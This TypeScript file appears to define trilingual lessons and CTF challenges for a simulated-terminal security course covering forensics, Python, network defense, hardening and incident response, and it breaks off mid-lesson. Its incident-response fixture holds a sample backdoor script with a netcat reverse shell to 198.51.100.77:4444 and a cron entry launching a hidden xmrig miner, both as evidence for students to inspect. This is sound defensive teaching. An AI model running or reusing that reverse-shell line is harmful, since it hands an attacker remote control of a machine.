// Qisqa yo'nalishlarning qo'shimcha bo'limlari: Forensics, Python, Network Defense, Hardening, Incident Response
import { getNode, resolvePath, type Tree } from '../terminal/fs';
import { netFolder, pcap, type Host } from '../terminal/net';
import type { Shell } from '../terminal/shell';
import type { Challenge, Check, Group, Lesson, Text } from './recruit';

const t = (uz: string, en: string, ru: string): Text => ({ uz, en, ru });
const lesson = (id: string, group: Group, command: string, full: string, syntax: string, what: Text, when: Text, task: Text, setup: Tree, check: Check): Lesson =>
  ({ id, group, command, full, syntax, what, when, task, setup, check });
const challenge = (id: string, difficulty: 1 | 2 | 3, points: number, title: Text, story: Text, task: Text, setup: Tree, hint: Text, check: Check): Challenge =>
  ({ id, difficulty, points, title, story, task, setup, hints: [hint], check });
const code = (command: string) => t(command, command, command);
const flag = (value: string): Check => (_s, line) => line === `submit CT{${value}}`;
const ran = (command: RegExp, expected?: RegExp): Check => (_s, line, r) => r.ok && command.test(line.trim()) && (!expected || expected.test(r.output));
const node = (s: Shell, path: string) => getNode(s.root, resolvePath(s.cwd, path, s.home));
const text = (s: Shell, path: string) => {
  const n = node(s, path);
  return n?.type === 'file' ? n.content : undefined;
};

// ---------- Forensics: dalilni saqlash va vaqt chizig'i ----------
const evidence: Tree = { 'disk.img': 'partition table\nuser files\nbrowser cache\n' };
const logs: Tree = {
  'events.log': '03:20 file deleted report.docx\n03:02 login admin 198.51.100.23\n03:14 usb inserted\n02:55 failed login admin 198.51.100.23\n',
  'access.log': '10.0.0.2 GET /\n198.51.100.23 GET /admin\n198.51.100.23 GET /backup.zip\n198.51.100.23 GET /passwd\n10.0.0.2 GET /logo.png\n',
  '.recent': 'secret_plan.pdf\npasswords.xlsx\n',
};

export const forensicsMore: Lesson[] = [
  lesson('fingerprint', 'evidence', 'sha256sum', 'file fingerprint', 'sha256sum disk.img',
    t('Xeş — faylning barmoq izi. Bitta harf özgarsa ham xeş butunlay boşqaça bölib qoladi.', 'A hash is a file\'s fingerprint. Change one letter and the hash changes completely.', 'Хеш — отпечаток файла. Измените одну букву, и хеш станет совсем другим.'),
    t('Dalilni olgan zahotingiz, unga tegişdan oldin.', 'As soon as you obtain evidence, before touching it.', 'Сразу после получения улики, до любых действий.'),
    t('disk.img xeşini hisoblang.', 'Compute the hash of disk.img.', 'Вычислите хеш disk.img.'), evidence, ran(/^sha256sum\s+disk\.img$/, /disk\.img/)),
  lesson('workcopy', 'evidence', 'cp', 'work on a copy', 'cp disk.img copy.img',
    t('Tergovçi asl dalil bilan işlamaydi: nusxa oladi va faqat nusxani tekşiradi.', 'An investigator never works on the original: they copy it and examine the copy.', 'Следователь не работает с оригиналом: делает копию и изучает её.'),
    t('Tahlilni boşlaşdan oldin.', 'Before starting any analysis.', 'Перед началом анализа.'),
    t('disk.img dan copy.img nusxasini yarating.', 'Copy disk.img to copy.img.', 'Скопируйте disk.img в copy.img.'), evidence, (s) => text(s, 'copy.img') !== undefined && text(s, 'copy.img') === text(s, 'disk.img')),
  lesson('verify', 'evidence', 'sha256sum', 'compare hashes', 'sha256sum disk.img copy.img',
    t('Ikki faylning xeşi bir xil bölsa, nusxa asliga aynan teng.', 'If two hashes match, the copy is identical to the original.', 'Если хеши совпадают, копия точно равна оригиналу.'),
    t('Sudda «dalil özgartirilmagan» deb isbotlaşda.', 'To prove in court that the evidence was not altered.', 'Чтобы доказать в суде, что улика не менялась.'),
    t('disk.img va copy.img xeşlarini birga çiqarib soliştiring.', 'Print the hashes of disk.img and copy.img together.', 'Выведите вместе хеши disk.img и copy.img.'), { ...evidence, 'copy.img': 'partition table\nuser files\nbrowser cache\n' }, ran(/^sha256sum\s+(disk\.img\s+copy\.img|copy\.img\s+disk\.img)$/)),
  lesson('readonly', 'evidence', 'chmod 400', 'protect evidence', 'chmod 400 disk.img',
    t('400 ruxsati: fayl faqat öqiladi, tasodifan özgartirib bölmaydi.', 'Mode 400 makes the file read-only so it cannot be changed by accident.', 'Права 400: только чтение, случайно изменить нельзя.'),
    t('Dalilni saqlaşga qöyganda.', 'When you store the evidence.', 'При сохранении улики.'),
    t('disk.img ni faqat öqiladigan qiling (400).', 'Make disk.img read-only (400).', 'Сделайте disk.img только для чтения (400).'), evidence, (s) => node(s, 'disk.img')?.mode === 0o400),

  lesson('hidden', 'timeline', 'ls -a', 'show hidden files', 'ls -a',
    t('Nuqta bilan boşlangan fayllar oddiy ls da körinmaydi. -a hammasini körsatadi.', 'Files starting with a dot are invisible to plain ls. -a shows them.', 'Файлы с точкой не видны обычному ls. Ключ -a показывает все.'),
    t('Yaşirilgan izlarni qidirişda.', 'When looking for hidden traces.', 'При поиске скрытых следов.'),
    t('Yaşirin fayllarni ham körsating.', 'List the hidden files too.', 'Покажите и скрытые файлы.'), logs, ran(/^ls\s+-\w*a\w*$/, /\.recent/)),
  lesson('order', 'timeline', 'sort', 'build a timeline', 'sort events.log',
    t('Voqealarni vaqt böyiça terib çiqsangiz, hujum qanday boşlanib, nima bilan tugagani körinadi.', 'Sorting events by time shows how the attack started and ended.', 'Отсортировав события по времени, видно, как шла атака.'),
    t('Hisobot yozişdan oldin.', 'Before writing the report.', 'Перед составлением отчёта.'),
    t('events.log ni vaqt tartibida çiqaring.', 'Print events.log in time order.', 'Выведите events.log по порядку времени.'), logs, ran(/^sort\s+events\.log$/, /^02:55/)),
  lesson('moment', 'timeline', 'grep', 'zoom into a moment', 'grep 03: events.log',
    t('grep bilan faqat kerakli soatdagi yozuvlarni ajratib olasiz.', 'grep pulls out only the entries from the hour you care about.', 'grep оставляет записи только нужного часа.'),
    t('Hodisa vaqti taxminan malum bölganda.', 'When you roughly know when it happened.', 'Когда примерно известно время инцидента.'),
    t('USB qaçon ulanganini toping.', 'Find when the USB was inserted.', 'Найдите, когда вставили USB.'), logs, ran(/^grep\s.*events\.log/, /usb/)),
  lesson('visitors', 'timeline', 'cut | sort | uniq -c', 'count visitors', "cut -d' ' -f1 access.log | sort | uniq -c",
    t('Har bir manzil neça marta kirganini sanaysiz. Eng faoli köpinça hujumçi böladi.', 'Count the visits per address. The busiest one is often the attacker.', 'Считаем обращения по адресам. Самый активный часто и есть атакующий.'),
    t('Katta logdan şubhali manzilni topişda.', 'To spot a suspicious address in a big log.', 'Чтобы найти подозрительный адрес в большом логе.'),
    t('access.log dagi har bir IP neça marta uçraşini sanang.', 'Count how often each IP appears in access.log.', 'Посчитайте, сколько раз встречается каждый IP в access.log.'), logs, ran(/access\.log.*\|\s*sort.*\|\s*uniq\s+-c/, /3\s+198\.51\.100\.23/)),
];

export const forensicsMoreChallenges: Challenge[] = [
  challenge('tampered', 2, 100, t('Qaysi nusxa buzilgan?', 'Which copy was altered?', 'Какую копию подменили?'),
    t('Uçta nusxadan bittasini kimdir yaşirinça özgartirgan.', 'Someone secretly changed one of three copies.', 'Кто-то тайно изменил одну из трёх копий.'),
    t('original.txt ga mos kelmaydigan faylni toping: submit CT{fayl_nomi} (.txt siz).', 'Find the file that differs from original.txt: submit CT{name} without .txt.', 'Найдите файл, отличающийся от original.txt: submit CT{имя} без .txt.'),
    { 'original.txt': 'pay 100 to ann\n', 'copy1.txt': 'pay 100 to ann\n', 'copy2.txt': 'pay 900 to ann\n', 'copy3.txt': 'pay 100 to ann\n' },
    code('sha256sum original.txt copy1.txt copy2.txt copy3.txt'), flag('copy2')),
  challenge('firstlogin', 2, 125, t('Birinçi qadam', 'The first move', 'Первый шаг'),
    t('Hujumçi tizimga kirişdan oldin ham iz qoldirgan.', 'The attacker left a trace even before getting in.', 'Атакующий оставил след ещё до входа.'),
    t('Eng birinçi voqea soat neçada bölgan? submit CT{HHMM}', 'What time was the very first event? submit CT{HHMM}', 'Во сколько было самое первое событие? submit CT{HHMM}'),
    logs, code('sort events.log'), flag('0255')),
];

// ---------- Python: funksiyalar va avtomatlashtirish ----------
const pyLog = 'Failed password from 198.51.100.77\nAccepted password from 10.0.0.2\nFailed password from 198.51.100.77\nFailed password from 203.0.113.4\nFailed password from 198.51.100.77\n';
const CHECK = 'def strong(password):\n    return len(password) >= 8\n\nfor p in ["123", "Winter2026!", "qwerty"]:\n    print(p, strong(p))\n';

export const pythonMore: Lesson[] = [
  lesson('length', 'functions', 'len()', 'length of text', 'python3 -c "print(len(\'P@ssw0rd\'))"',
    t('len() matn yoki röyxat uzunligini aytadi.', 'len() tells the length of a text or a list.', 'len() возвращает длину строки или списка.'),
    t('Parol yetarliça uzunligini tekşirişda.', 'To check a password is long enough.', 'Чтобы проверить длину пароля.'),
    t('P@ssw0rd uzunligini çiqaring.', 'Print the length of P@ssw0rd.', 'Выведите длину P@ssw0rd.'), {}, ran(/^python3?\s+-c.*len\(.*P@ssw0rd/, /^8$/)),
  lesson('split', 'functions', '.split()', 'cut text apart', 'python3 -c "print(\'10.0.0.5\'.split(\'.\'))"',
    t('split() matnni berilgan belgi böyiça bölaklarga ajratadi.', 'split() breaks text into pieces at a separator.', 'split() разбивает строку по разделителю.'),
    t('Log qatoridan IP yoki sözni ajratib olişda.', 'To pull an IP or a word out of a log line.', 'Чтобы достать IP или слово из строки лога.'),
    t('10.0.0.5 ni nuqta böyiça böling.', 'Split 10.0.0.5 at the dots.', 'Разбейте 10.0.0.5 по точкам.'), {}, ran(/^python3?\s+-c.*split/, /\['10', '0', '0', '5'\]/)),
  lesson('fstring', 'functions', 'f-string', 'text with variables', 'python3 -c "ip = \'10.0.0.5\'; print(f\'Scanning {ip}\')"',
    t('f bilan boşlangan matn içiga özgaruvçini {} orqali qöyasiz.', 'A string starting with f lets you insert variables with {}.', 'В строку с f переменные вставляются через {}.'),
    t('Tuşunarli hisobot çiqarişda.', 'For readable reports.', 'Для понятных отчётов.'),
    t('ip özgaruvçisi bilan «Scanning 10.0.0.5» deb çiqaring.', 'Print "Scanning 10.0.0.5" using an ip variable.', 'Выведите «Scanning 10.0.0.5» через переменную ip.'), {}, ran(/^python3?\s+-c.*f['"].*\{ip\}/, /Scanning 10\.0\.0\.5/)),
  lesson('define', 'functions', 'def', 'your own function', 'python3 check.py',
    t('def bilan öz funksiyangizni yozasiz va uni köp marta çaqirasiz. Avval cat bilan kodni öqing.', 'def creates your own function that you can call many times. Read the code with cat first.', 'def создаёт свою функцию, её можно вызывать много раз. Сначала прочитайте код через cat.'),
    t('Bir xil tekşiruvni qayta-qayta yozmaslik uçun.', 'So you do not write the same check twice.', 'Чтобы не писать одну проверку дважды.'),
    t('check.py ni işga tuşiring.', 'Run check.py.', 'Запустите check.py.'), { 'check.py': CHECK }, ran(/^python3?\s+check\.py$/, /Winter2026! True/)),

  lesson('countfail', 'automation', '.count()', 'count matches', 'python3 -c "print(open(\'auth.log\').read().count(\'Failed\'))"',
    t('Faylni öqib, söz neça marta uçraşini bitta qatorda sanaysiz.', 'Read a file and count a word in a single line.', 'Читаем файл и считаем слово одной строкой.'),
    t('Neçta muvaffaqiyatsiz kiriş bölganini bilişda.', 'To see how many logins failed.', 'Чтобы узнать число неудачных входов.'),
    t('auth.log da Failed neça marta borligini çiqaring.', 'Print how many times Failed appears in auth.log.', 'Выведите, сколько раз Failed встречается в auth.log.'), { 'auth.log': pyLog }, ran(/^python3?\s+-c.*count\(/, /^4$/)),
  lesson('filter', 'automation', 'for + if', 'filter lines', 'python3 filter.py',
    t('Sikl har bir qatorni köradi, if esa keraklisini tanlaydi.', 'A loop looks at every line and if picks the ones you need.', 'Цикл просматривает строки, а if отбирает нужные.'),
    t('Katta logdan faqat xavfli qatorlarni oliş.', 'To keep only the dangerous lines of a big log.', 'Чтобы оставить только опасные строки лога.'),
    t('filter.py ni işga tuşiring.', 'Run filter.py.', 'Запустите filter.py.'), { 'auth.log': pyLog, 'filter.py': 'for line in open("auth.log").read().splitlines():\n    if "Failed" in line:\n        print(line.split()[-1])\n' }, ran(/^python3?\s+filter\.py$/, /198\.51\.100\.77/)),
  lesson('save', 'automation', 'write()', 'save a result', 'python3 -c "f = open(\'report.txt\', \'w\'); f.write(\'done\'); f.close()"',
    t('"w" rejimi faylni yozişga oçadi, write() matn yozadi, close() faylni yopib saqlaydi.', 'Mode "w" opens a file for writing, write() adds text and close() saves it.', 'Режим "w" открывает файл на запись, write() пишет текст, close() сохраняет.'),
    t('Skript natijasini hisobotga yozişda.', 'To save a script\'s result in a report.', 'Чтобы сохранить результат в отчёт.'),
    t('report.txt fayliga done sözini yozing.', 'Write done into report.txt.', 'Запишите done в report.txt.'), {}, (s) => text(s, 'report.txt')?.trim() === 'done'),
  lesson('md5', 'automation', 'hashlib.md5', 'old hash', 'python3 -c "import hashlib; print(hashlib.md5(b\'admin\').hexdigest())"',
    t('MD5 eski va kuçsiz xeş. Unda saqlangan parollar oson topiladi, şuning uçun uni tanib oliş kerak.', 'MD5 is an old, weak hash. Passwords stored with it are easy to crack, so learn to recognise it.', 'MD5 — старый слабый хеш. Пароли в нём легко подобрать, поэтому важно его узнавать.'),
    t('Eski tizimlarni audit qilişda.', 'When auditing old systems.', 'При аудите старых систем.'),
    t('admin sözining MD5 xeşini çiqaring.', 'Print the MD5 hash of admin.', 'Выведите MD5-хеш слова admin.'), {}, ran(/^python3?\s+-c.*md5.*admin/, /^21232f297a57a5a743894a0e4a801fc3$/)),
];

export const pythonMoreChallenges: Challenge[] = [
  challenge('bigports', 2, 100, t('Yuqori portlar', 'High ports', 'Высокие порты'),
    t('Skaner portlar röyxatini berdi. 1024 dan katta portlar tekşirilişi kerak.', 'A scanner returned a list of ports. Those above 1024 need checking.', 'Сканер выдал список портов. Те, что выше 1024, надо проверить.'),
    t('ports.txt da 1024 dan katta neçta port bor? submit CT{son}', 'How many ports in ports.txt are above 1024? submit CT{number}', 'Сколько портов в ports.txt больше 1024? submit CT{число}'),
    { 'ports.txt': '22\n80\n443\n3306\n8080\n4444\n53\n' }, code('sort -n ports.txt'), flag('3')),
  challenge('topip', 2, 125, t('Eng tajovuzkor', 'The most aggressive', 'Самый настойчивый'),
    t('Serverga parol taxmin qilib hujum bölyapti.', 'Someone is guessing passwords on the server.', 'Кто-то подбирает пароли к серверу.'),
    t('Eng köp Failed bergan IP ni toping, nuqtalar örniga _ : submit CT{1_2_3_4}', 'Find the IP with most failures, dots as _: submit CT{1_2_3_4}', 'Найдите IP с наибольшим числом ошибок, точки замените на _: submit CT{1_2_3_4}'),
    { 'auth.log': pyLog }, code('grep Failed auth.log'), flag('198_51_100_77')),
];

// ---------- Network Defense: ochiq xizmatlar va tekshiruv ----------
const SERVER: Host[] = [{ ip: '10.0.0.5', name: 'server', os: 'Linux 5.4 - 5.15', ports: [{ port: 22, service: 'ssh', version: 'OpenSSH 8.9p1' }, { port: 80, service: 'http', version: 'nginx 1.18.0' }] }];
const WEB = pcap([
  ['0.010000', '10.0.0.2', '10.0.0.5', 'HTTP', 'GET /index.html HTTP/1.1'],
  ['0.020000', '198.51.100.8', '10.0.0.5', 'HTTP', 'GET /.env HTTP/1.1'],
  ['0.030000', '198.51.100.8', '10.0.0.5', 'HTTP', 'GET /admin HTTP/1.1'],
  ['0.040000', '10.0.0.5', '198.51.100.8', 'HTTP', 'HTTP/1.1 404 Not Found'],
  ['0.050000', '10.0.0.3', '10.0.0.5', 'TCP', '50111 → 443 [SYN]'],
]);
const net: Tree = netFolder({ hosts: SERVER }, { 'web.pcap': WEB });

export const netdefMore: Lesson[] = [
  lesson('ownscan', 'exposure', 'nmap', 'scan your own server', 'nmap 10.0.0.5',
    t('Himoyaçi öz serverini hujumçi közi bilan tekşiradi: qaysi eşiklar tashqaridan körinyapti.', 'A defender scans their own server to see which doors are visible from outside.', 'Защитник сканирует свой сервер, чтобы увидеть открытые снаружи двери.'),
    t('Server işga tuşgandan keyin va har özgarişdan söng. Faqat özingizniki yoki ruxsat berilgan tizim.', 'After launching or changing a server. Only systems you own or may test.', 'После запуска и изменений. Только свои или разрешённые системы.'),
    t('10.0.0.5 ni skanerlang.', 'Scan 10.0.0.5.', 'Просканируйте 10.0.0.5.'), net, ran(/^nmap\s+10\.0\.0\.5$/, /22\/tcp/)),
  lesson('versions', 'exposure', 'nmap -sV', 'find versions', 'nmap -sV 10.0.0.5',
    t('-sV xizmat versiyasini aniqlaydi. Eski versiyada malum zaiflik bölişi mumkin.', '-sV detects service versions. Old versions may have known holes.', '-sV определяет версии. В старых бывают известные уязвимости.'),
    t('Nimani yangilaş kerakligini bilişda.', 'To learn what needs updating.', 'Чтобы понять, что обновить.'),
    t('10.0.0.5 dagi xizmatlar versiyasini aniqlang.', 'Detect the service versions on 10.0.0.5.', 'Определите версии служб на 10.0.0.5.'), net, ran(/^nmap\s+-sV\s+10\.0\.0\.5$/, /nginx 1\.18\.0/)),
  lesson('listening', 'exposure', 'ss -tuln', 'local open ports', 'ss -tuln',
    t('Serverning özidan turib qaysi portlar tinglayotganini körasiz.', 'See which ports are listening from the server itself.', 'Видим, какие порты слушает сам сервер.'),
    t('Skaner natijasini tasdiqlaşda.', 'To confirm what the scanner found.', 'Чтобы подтвердить результат сканера.'),
    t('Tinglayotgan portlarni körsating.', 'Show the listening ports.', 'Покажите слушающие порты.'), net, ran(/^ss\s+-\w*l\w*$/, /LISTEN/)),
  lesson('ratelimit', 'exposure', 'ufw limit', 'slow down guessing', 'sudo ufw limit 22/tcp',
    t('limit qoidasi bir manzildan juda köp ulanişni vaqtinça töxtatadi.', 'A limit rule temporarily blocks an address that connects too often.', 'Правило limit блокирует слишком частые подключения.'),
    t('SSH ga parol taxmin qiliş hujumiga qarşi.', 'Against SSH password guessing.', 'Против подбора паролей по SSH.'),
    t('22/tcp portiga çeklov qöying.', 'Rate-limit port 22/tcp.', 'Ограничьте порт 22/tcp.'), net, (s) => s.firewall.rules.includes('22/tcp LIMIT')),

  lesson('httponly', 'investigate', 'tshark -Y http', 'web traffic only', 'tshark -r web.pcap -Y http',
    t('http filtri faqat veb sörov va javoblarni qoldiradi.', 'The http filter keeps only web requests and replies.', 'Фильтр http оставляет только веб-запросы и ответы.'),
    t('Saytga hujumni tekşirişda.', 'When investigating an attack on a site.', 'При расследовании атаки на сайт.'),
    t('web.pcap dagi HTTP paketlarni körsating.', 'Show the HTTP packets in web.pcap.', 'Покажите HTTP-пакеты в web.pcap.'), net, ran(/^tshark\s+-r\s+web\.pcap\s+-Y\s+["']?http["']?$/, /GET \/\.env/)),
  lesson('secretfile', 'investigate', 'frame contains', 'probing for secrets', 'tshark -r web.pcap -Y "frame contains .env"',
    t('.env faylida parollar turadi. Uni söragan odam deyarli aniq hujumçi.', 'The .env file holds passwords. Whoever asks for it is almost surely attacking.', 'В .env лежат пароли. Кто его запрашивает — почти наверняка атакующий.'),
    t('Razvedka urinişlarini topişda.', 'To catch reconnaissance attempts.', 'Чтобы поймать разведку.'),
    t('.env söralgan paketni toping.', 'Find the packet requesting .env.', 'Найдите пакет с запросом .env.'), net, ran(/web\.pcap.*frame contains\s+["']?\.env/, /198\.51\.100\.8/)),
  lesson('countpk', 'investigate', 'wc -l', 'how much traffic', 'tshark -r web.pcap | wc -l',
    t('Paketlar sonini sanab, trafik odatdagidan köpmi-yöqmi baholaysiz.', 'Counting packets shows whether traffic is unusually high.', 'Подсчёт пакетов показывает, не слишком ли много трафика.'),
    t('DDoS belgisini sezişda.', 'To notice signs of a DDoS.', 'Чтобы заметить признаки DDoS.'),
    t('web.pcap da neçta paket borligini sanang.', 'Count the packets in web.pcap.', 'Посчитайте пакеты в web.pcap.'), net, ran(/web\.pcap.*\|\s*wc\s+-l/, /^\s*5\b/)),
  lesson('export', 'investigate', '>', 'save the evidence', 'tshark -r web.pcap -Y "ip.addr == 198.51.100.8" > attacker.txt',
    t('> natijani faylga yozadi: hujumçi paketlari alohida dalil böladi.', '> writes the output to a file, keeping the attacker\'s packets as evidence.', '> записывает вывод в файл — пакеты атакующего станут уликой.'),
    t('Hisobotga ilova tayyorlaşda.', 'When preparing an attachment for the report.', 'При подготовке приложения к отчёту.'),
    t('198.51.100.8 paketlarini attacker.txt ga saqlang.', 'Save the packets of 198.51.100.8 to attacker.txt.', 'Сохраните пакеты 198.51.100.8 в attacker.txt.'), net, (s) => !!text(s, 'attacker.txt')?.includes('/.env')),
];

export const netdefMoreChallenges: Challenge[] = [
  challenge('oldversion', 1, 75, t('Eski xizmat', 'The old service', 'Старая служба'),
    t('Audit: veb-server versiyasi hisobotga kerak.', 'An audit needs the web server version.', 'Для аудита нужна версия веб-сервера.'),
    t('nginx versiyasini toping: submit CT{x.y.z}', 'Find the nginx version: submit CT{x.y.z}', 'Найдите версию nginx: submit CT{x.y.z}'),
    net, code('nmap -sV 10.0.0.5'), flag('1.18.0')),
  challenge('probe', 2, 125, t('Pusib yurgan', 'The prowler', 'Разведчик'),
    t('Kimdir saytdan maxfiy fayllarni qidiryapti. Uni topib, bloklang.', 'Someone is hunting for secret files on the site. Find and block them.', 'Кто-то ищет на сайте секретные файлы. Найдите и заблокируйте.'),
    t('web.pcap dan hujumçini toping va firewall da bloklang.', 'Find the attacker in web.pcap and block them on the firewall.', 'Найдите атакующего в web.pcap и заблокируйте в файрволе.'),
    net, code('sudo ufw deny from <IP>'), (s) => s.firewall.rules.includes('198.51.100.8 DENY') && s.firewall.rules.filter((r) => r.endsWith('DENY')).length === 1),
];

// ---------- Hardening: hisoblar va yangilanishlar ----------
const secrets: Tree = { 'app.env': 'DB_PASSWORD=Winter2026\n', 'passwords.txt': 'admin:admin123\n' };

export const hardeningMore: Lesson[] = [
  lesson('who', 'accounts', 'cat /etc/passwd', 'list accounts', 'cat /etc/passwd',
    t('/etc/passwd da tizimdagi hamma hisoblar yozilgan.', '/etc/passwd lists every account on the system.', 'В /etc/passwd перечислены все учётные записи.'),
    t('Begona yoki unutilgan hisobni qidirişda.', 'To find unknown or forgotten accounts.', 'Чтобы найти чужие или забытые аккаунты.'),
    t('Hisoblar röyxatini köring.', 'View the list of accounts.', 'Посмотрите список аккаунтов.'), {}, ran(/^cat\s+\/etc\/passwd$/, /root/)),
  lesson('newuser', 'accounts', 'useradd', 'personal account', 'sudo useradd deploy',
    t('Har bir odam yoki xizmat öz hisobi bilan işlaşi kerak, root bilan emas.', 'Every person or service should use their own account, not root.', 'У каждого человека и службы должен быть свой аккаунт, не root.'),
    t('Yangi xodim yoki xizmat qöşilganda.', 'When a person or service joins.', 'Когда появляется сотрудник или служба.'),
    t('deploy nomli hisob yarating.', 'Create an account called deploy.', 'Создайте аккаунт deploy.'), {}, ran(/^sudo\s+(useradd|adduser)\s+(-m\s+)?deploy$/)),
  lesson('removeuser', 'accounts', 'userdel', 'remove old accounts', 'sudo userdel intern',
    t('Ketgan odamning hisobi qolib ketsa, u orqali kirib kelişlari mumkin.', 'An account left behind by someone who quit is a way in.', 'Забытый аккаунт ушедшего сотрудника — лазейка.'),
    t('Xodim işdan ketgan kuni.', 'The day someone leaves.', 'В день увольнения.'),
    t('intern hisobini yarating (sudo useradd intern), keyin uni öçiring.', 'Create intern (sudo useradd intern), then delete it.', 'Создайте intern (sudo useradd intern), затем удалите.'), {}, (s, line, r) => r.ok && /^sudo\s+userdel\s+(-r\s+)?intern$/.test(line.trim()) && !/^intern:/m.test(text(s, '/etc/passwd') ?? '')),
  lesson('newpass', 'accounts', 'passwd', 'change a password', 'sudo passwd root',
    t('Standart yoki sizib çiqqan parol darhol almaştirilishi kerak.', 'Default or leaked passwords must be changed at once.', 'Стандартные и утёкшие пароли меняют немедленно.'),
    t('Yangi server olinganda va hodisadan keyin.', 'On a new server and after an incident.', 'На новом сервере и после инцидента.'),
    t('root parolini almaştiring.', 'Change the root password.', 'Смените пароль root.'), {}, ran(/^sudo\s+passwd\s+root$/, /updated/)),

  lesson('refresh', 'updates', 'apt update', 'refresh package list', 'sudo apt update',
    t('Mavjud yangilanişlar röyxatini yuklaydi.', 'Downloads the list of available updates.', 'Загружает список доступных обновлений.'),
    t('Har qanday örnatişdan oldin.', 'Before installing anything.', 'Перед любой установкой.'),
    t('Paketlar röyxatini yangilang.', 'Refresh the package list.', 'Обновите список пакетов.'), {}, ran(/^sudo\s+apt(-get)?\s+update$/)),
  lesson('upgrade', 'updates', 'apt upgrade', 'install updates', 'sudo apt upgrade',
    t('Örnatilgan dasturlarni yangilaydi. Köp hujumlar yangilanmagan dastur orqali böladi.', 'Updates installed software. Many attacks use unpatched programs.', 'Обновляет программы. Многие атаки идут через непропатченное ПО.'),
    t('Muntazam ravişda, kamida haftada bir.', 'Regularly, at least weekly.', 'Регулярно, хотя бы раз в неделю.'),
    t('Yangilanişlarni örnating.', 'Install the updates.', 'Установите обновления.'), {}, ran(/^sudo\s+apt(-get)?\s+upgrade(\s+-y)?$/)),
  lesson('brute', 'updates', 'apt install fail2ban', 'auto-block guessers', 'sudo apt install fail2ban',
    t('fail2ban köp marta xato parol kiritgan manzilni özi bloklaydi.', 'fail2ban automatically blocks addresses that keep failing to log in.', 'fail2ban сам блокирует адреса после неудачных входов.'),
    t('Internetga oçiq har bir serverda.', 'On every internet-facing server.', 'На каждом сервере, открытом в интернет.'),
    t('fail2ban ni örnating.', 'Install fail2ban.', 'Установите fail2ban.'), {}, (s) => s.packages.has('fail2ban')),
  lesson('private', 'updates', 'chmod 600', 'hide secrets', 'chmod 600 app.env',
    t('Parol yozilgan faylni faqat egasi öqiy olsin.', 'Only the owner should be able to read a file with passwords.', 'Файл с паролями должен читать только владелец.'),
    t('Sozlama fayllarini joylaganda.', 'When deploying configuration files.', 'При размещении конфигов.'),
    t('app.env ruxsatini 600 qiling.', 'Set app.env to 600.', 'Установите app.env права 600.'), secrets, (s) => node(s, 'app.env')?.mode === 0o600),
];

export const hardeningMoreChallenges: Challenge[] = [
  challenge('accounts', 2, 100, t('Yangi administrator', 'The new admin', 'Новый администратор'),
    t('Jamoaga ops ismli administrator qöşildi. Root parolini heç kimga bermaymiz.', 'An admin called ops joined. We never share the root password.', 'В команду пришёл админ ops. Пароль root никому не даём.'),
    t('ops hisobini yarating va uni sudo guruhiga qöşing.', 'Create ops and add it to the sudo group.', 'Создайте ops и добавьте в группу sudo.'),
    {}, code('sudo useradd ops ; sudo usermod -aG sudo ops'), (s) => (text(s, '/etc/group') ?? '').split('\n').some((l) => /^sudo:/.test(l) && /[:,]ops(,|$)/.test(l))),
  challenge('leftovers', 2, 125, t('Unutilgan parollar', 'Forgotten passwords', 'Забытые пароли'),
    t('Serverda parollar oçiq turibdi.', 'Passwords are lying around on the server.', 'Пароли на сервере лежат открыто.'),
    t('passwords.txt ni öçiring va app.env ni 600 qiling.', 'Delete passwords.txt and set app.env to 600.', 'Удалите passwords.txt и установите app.env права 600.'),
    secrets, code('rm passwords.txt ; chmod 600 app.env'), (s) => !node(s, 'passwords.txt') && node(s, 'app.env')?.mode === 0o600),
];

// ---------- Incident Response: tahlil va hisobot ----------
const scene: Tree = {
  'auth.log': 'Dec 05 10:07 sshd: Failed password for root from 198.51.100.77\nDec 05 10:08 sshd: Failed password for root from 198.51.100.77\nDec 05 10:11 sshd: Accepted password for root from 198.51.100.77\n',
  'backdoor.sh': '#!/bin/sh\nnc -e /bin/sh 198.51.100.77 4444\n',
  'cron.d': { update: '* * * * * nobody /tmp/.x/xmrig\n', backup: '0 3 * * * root /usr/local/bin/backup.sh\n' },
};

export const irMore: Lesson[] = [
  lesson('attempts', 'analysis', 'grep | wc -l', 'count the attempts', 'grep Failed auth.log | wc -l',
    t('Neçta urinişdan keyin hujumçi kirganini sanaysiz.', 'Count how many tries it took the attacker to get in.', 'Считаем, с какой попытки вошёл атакующий.'),
    t('Hisobotda hujum kölamini körsatişda.', 'To show the scale of the attack in a report.', 'Чтобы показать масштаб атаки в отчёте.'),
    t('Muvaffaqiyatsiz urinişlar sonini sanang.', 'Count the failed attempts.', 'Посчитайте неудачные попытки.'), scene, ran(/^grep\s+.*Failed.*auth\.log\s*\|\s*wc\s+-l$/, /^\s*2\b/)),
  lesson('findscripts', 'analysis', 'find -name', 'hunt for scripts', 'find . -name "*.sh"',
    t('Hujumçilar köpinça skript qoldiradi. find ularni hamma papkadan qidiradi.', 'Attackers often leave scripts behind. find searches every folder.', 'Атакующие часто оставляют скрипты. find ищет во всех папках.'),
    t('Zararli fayl qayerdaligini bilmaganda.', 'When you do not know where the malicious file is.', 'Когда неизвестно, где вредный файл.'),
    t('Hamma .sh fayllarni toping.', 'Find all .sh files.', 'Найдите все файлы .sh.'), scene, ran(/^find\s+.*-name\s+["']?\*\.sh["']?$/, /backdoor\.sh/)),
  lesson('inspect', 'analysis', 'cat', 'read without running', 'cat backdoor.sh',
    t('Şubhali skriptni heç qaçon işga tuşirmang, faqat öqing.', 'Never run a suspicious script, only read it.', 'Никогда не запускайте подозрительный скрипт, только читайте.'),
    t('U nima qilişini tuşunişda.', 'To understand what it does.', 'Чтобы понять, что он делает.'),
    t('backdoor.sh içini öqing.', 'Read backdoor.sh.', 'Прочитайте backdoor.sh.'), scene, ran(/^cat\s+backdoor\.sh$/, /4444/)),
  lesson('schedule', 'analysis', 'cat cron.d/*', 'scheduled tasks', 'cat cron.d/update',
    t('cron — vaqti-vaqti bilan işlaydigan vazifalar. Hujumçi özini şu yerga yozib, qayta tirilib turadi.', 'cron runs tasks on a schedule. Attackers hide there so they come back.', 'cron запускает задачи по расписанию. Атакующие прячутся там, чтобы возвращаться.'),
    t('Öçirilgan zararli dastur yana paydo bölsa.', 'When removed malware keeps coming back.', 'Когда удалённый вредонос возвращается.'),
    t('cron.d/update ni öqing.', 'Read cron.d/update.', 'Прочитайте cron.d/update.'), scene, ran(/^cat\s+cron\.d\/update$/, /xmrig/)),

  lesson('folder', 'reporting', 'mkdir + cp', 'collect evidence', 'mkdir evidence ; cp auth.log evidence/',
